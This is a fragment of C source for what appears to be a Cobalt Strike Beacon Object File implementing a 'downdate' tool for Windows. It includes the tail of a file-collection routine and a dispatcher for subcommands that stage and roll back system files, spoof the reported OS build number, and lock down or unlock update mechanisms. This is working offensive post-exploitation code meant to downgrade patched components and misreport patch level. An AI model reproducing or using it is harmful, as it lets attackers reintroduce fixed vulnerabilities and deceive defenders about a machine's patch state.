            uout("COLLECTED\t%s\t%s\t%lu\t%s\t%s\n", outp, src, (unsigned long)bytes, vs, sha);
            okc++;
        }
    }

    /* Write manifest.tsv in staging dir for offline reverse inventory */
    char mpath[600];
    dd_copy(mpath, clean_out, sizeof(mpath)); dd_append(mpath, "\\manifest.tsv", sizeof(mpath));
    HANDLE mf = KERNEL32$CreateFileA(mpath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (mf != INVALID_HANDLE_VALUE) {
        /* Manifest is informational — the authoritative per-file lines are above (COLLECTED ...). */
        const char *mh = "staging_file\tsource_file\tbytes\tversion\n";
        DWORD w = 0; KERNEL32$WriteFile(mf, mh, (DWORD)dd_strlen(mh), &w, NULL);
        KERNEL32$CloseHandle(mf);
    }

    uout("[*] Collected %d file(s) (SHA-256 verified in-stream) into %s\n", okc, clean_out);
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, buf64k);
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, srcs);
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, want_ver_name);
    return okc > 0;
}

void go(char *args, int alen) {
    datap p;
    BeaconDataParse(&p, args, alen);
    int cmd = CMD_INFO, flags = 0, timeout = 5, count = 0, ubr = 0;
    if (BeaconDataLength(&p) >= 4) cmd = BeaconDataInt(&p);
    if (BeaconDataLength(&p) >= 4) flags = BeaconDataInt(&p);
    if (BeaconDataLength(&p) >= 4) timeout = BeaconDataInt(&p);

    char backup_dir[520], out_dir[520], sbuild[64];
    backup_dir[0] = out_dir[0] = sbuild[0] = 0;
    int n = 0;
    if (BeaconDataLength(&p) > 0) {
        char *s = BeaconDataExtract(&p, &n);
        if (s && n > 0) { int c = n < 519 ? n : 519; dd_memcpy(backup_dir, s, c); backup_dir[c] = 0; }
    }
    if (BeaconDataLength(&p) > 0) {
        char *s = BeaconDataExtract(&p, &n);
        if (s && n > 0) { int c = n < 519 ? n : 519; dd_memcpy(out_dir, s, c); out_dir[c] = 0; }
    }
    if (BeaconDataLength(&p) >= 4) count = BeaconDataInt(&p);
    if (BeaconDataLength(&p) > 0) {
        char *s = BeaconDataExtract(&p, &n);
        if (s && n > 0) { int c = n < 63 ? n : 63; dd_memcpy(sbuild, s, c); sbuild[c] = 0; }
    }
    if (BeaconDataLength(&p) >= 4) ubr = BeaconDataInt(&p);

    if (!backup_dir[0]) dd_copy(backup_dir, "C:\\ProgramData\\downdate\\backup", sizeof(backup_dir));
    if (!out_dir[0]) dd_copy(out_dir, "C:\\Users\\Public\\downdate-collect", sizeof(out_dir));
    { char tmpb[520]; norm_path(backup_dir, tmpb, sizeof(tmpb)); dd_copy(backup_dir, tmpb, sizeof(backup_dir)); }
    { char tmpb[520]; norm_path(out_dir, tmpb, sizeof(tmpb)); dd_copy(out_dir, tmpb, sizeof(out_dir)); }

    Pair *pairs = NULL;
    if (count < 0) count = 0;
    int max_in = (cmd == CMD_COLLECT) ? MAX_COLLECT : MAX_PAIRS;
    if (count > max_in) count = max_in;
    pairs = (Pair *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sizeof(Pair) * max_in);
    if (!pairs) return;

    for (int i = 0; i < count; i++) {
        char *s1 = NULL, *s2 = NULL;
        int n1 = 0, n2 = 0;
        if (BeaconDataLength(&p) > 0) s1 = BeaconDataExtract(&p, &n1);
        if (BeaconDataLength(&p) > 0) s2 = BeaconDataExtract(&p, &n2);
        char t1[520], t2[520];
        t1[0] = t2[0] = 0;
        if (s1 && n1 > 0) { int c = n1 < 519 ? n1 : 519; dd_memcpy(t1, s1, c); t1[c] = 0; }
        if (s2 && n2 > 0) { int c = n2 < 519 ? n2 : 519; dd_memcpy(t2, s2, c); t2[c] = 0; }
        norm_path(t1, pairs[i].src, sizeof(pairs[i].src));
        norm_path(t2, pairs[i].dst, sizeof(pairs[i].dst));
    }

    switch (cmd) {
        case CMD_INFO:
            print_info();
            break;
        case CMD_STAGE:
            do_stage(pairs, count, flags, timeout > 0 ? timeout : 5, backup_dir);
            break;
        case CMD_ROLLBACK:
            do_rollback(pairs, count, flags, timeout > 0 ? timeout : 5, backup_dir);
            break;
        case CMD_COLLECT:
            do_collect_strong(pairs, count, flags, out_dir, sbuild);
            break;
        case CMD_SPOOF:
            do_spoof(sbuild, ubr, flags);
            break;
        case CMD_LOCKDOWN:
            do_lockdown((flags & F_DRYRUN) != 0, (flags & F_LK_SOFT) != 0, (flags & F_LK_STOP) != 0);
            break;
        case CMD_UNLOCK:
            ul_strong_main((flags & F_DRYRUN) != 0, (flags & F_LK_SOFT) != 0, (flags & F_CLEAR_PENDING) != 0);
            break;
        default:
            uout("[-] Unknown downdate subcommand %d\n", cmd);
            break;
    }

    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, pairs);
}
